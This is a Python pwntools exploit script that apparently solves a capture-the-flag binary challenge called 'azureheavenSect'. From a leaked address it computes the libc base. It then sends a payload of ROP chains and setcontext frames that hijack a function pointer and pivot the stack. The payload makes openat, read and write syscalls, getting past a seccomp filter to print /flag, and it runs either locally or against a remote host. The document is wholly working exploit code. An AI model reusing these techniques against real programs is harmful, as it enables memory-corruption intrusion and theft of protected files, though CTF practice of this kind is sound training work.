#!/usr/bin/env python3
from pwn import *
import sys, os

context.arch = 'amd64'
context.log_level = 'info'

LIBC = './libc.so.6'
libc = ELF(LIBC, checksec=False)

POP_RAX = libc.symbols['setcontext'] + 0  # placeholder, replaced below
# gadgets found via ROPgadget
POP_RAX = 0xdd337
POP_RDI = 0x10c08d
POP_RSI = 0x110b7d
SYSCALL_RET = libc.symbols['getppid'] + 9  # seccomp-allowed syscall site
SETCONTEXT = libc.symbols['setcontext']

REMOTE_PATH = b'/flag'
LOCAL_PATH = b'/tmp/flagtest'

def p64_at(buf, off, val):
    buf[off:off+8] = p64(val)

def build(s, read_addr, path):
    libc_base = read_addr - libc.symbols['read']
    log.info(f'stack={hex(s)} read={hex(read_addr)} libc_base={hex(libc_base)}')
    sc = libc_base + SETCONTEXT
    syscall = libc_base + SYSCALL_RET
    pop_rax = libc_base + POP_RAX
    pop_rdi = libc_base + POP_RDI
    pop_rsi = libc_base + POP_RSI

    b = bytearray(0x10018)
    # ucontext1 @ 0
    u1 = 0x000
    p64_at(b, u1+0x88, 0)              # rdx = 0 (openat flags)
    p64_at(b, u1+0xa0, s+0x500)        # rsp -> chain1
    p64_at(b, u1+0xa8, pop_rax)        # rip
    p64_at(b, u1+0xe0, s+0x2200)       # fpregs env
    # chain1 @ 0x500 : openat(AT_FDCWD, path, 0, 0)
    c1 = 0x500
    chain = [
        pop_rax, 257,
        pop_rdi, 0xffffffffffffff9c,
        pop_rsi, s+0x2100,
        syscall,
        pop_rdi, s+0x1000,
        sc,
    ]
    for i, v in enumerate(chain):
        p64_at(b, c1+8*i, v)
    # ucontext2 @ 0x1000 : read(fd=3, out, 0x200)
    u2 = 0x1000
    p64_at(b, u2+0x68, 3)              # rdi = fd
    p64_at(b, u2+0x70, s+0x2000)       # rsi = out
    p64_at(b, u2+0x88, 0x200)          # rdx = len
    p64_at(b, u2+0xa0, s+0x1500)       # rsp -> chain2
    p64_at(b, u2+0xa8, syscall)        # read (rax forced 0)
    p64_at(b, u2+0xe0, s+0x2200)
    # chain2 @ 0x1500 : write(1, out, 0x200); exit(0)
    c2 = 0x1500
    chain2 = [
        pop_rax, 1,
        pop_rdi, 1,
        pop_rsi, s+0x2000,
        syscall,
        pop_rax, 60,
        pop_rdi, 0,
        syscall,
    ]
    for i, v in enumerate(chain2):
        p64_at(b, c2+8*i, v)
    # path string
    b[0x2100:0x2100+len(path)] = path
    # hijacked function pointer at s+0x10000
    p64_at(b, 0x10000, sc)
    assert len(b) == 0x10018
    return bytes(b)

def run_local(path=LOCAL_PATH):
    # create test flag file
    with open('/tmp/flagtest','wb') as f:
        f.write(b'nite{local_test_flag}\n')
    ld = './ld-linux-x86-64.so.2'
    io = process([ld, '--library-path', '.', './azureheavenSect'], cwd=os.getcwd(),
                 env={**os.environ})
    line = io.recvline_contains(b'0x')
    while b'0x' not in line:
        line = io.recvline()
    parts = line.split()
    s = int(parts[0], 16); read_addr = int(parts[1], 16)
    payload = build(s, read_addr, path)
    io.send(payload)
    out = io.recvall(timeout=5)
    print(out)
    return out

def run_remote(host, port, path=REMOTE_PATH):
    context.log_level='error'
    r = remote(host, port, ssl=True)
    line = r.recvline_contains(b'0x')
    parts = line.split()
    s = int(parts[0], 16); read_addr = int(parts[1], 16)
    payload = build(s, read_addr, path)
    r.send(payload)
    out = r.recvall(timeout=8)
    print(out.decode(errors='replace'))
    return out

if __name__ == '__main__':
    if len(sys.argv) >= 3 and sys.argv[1] == 'remote':
        run_remote(sys.argv[2], int(sys.argv[3]))
    else:
        run_local()
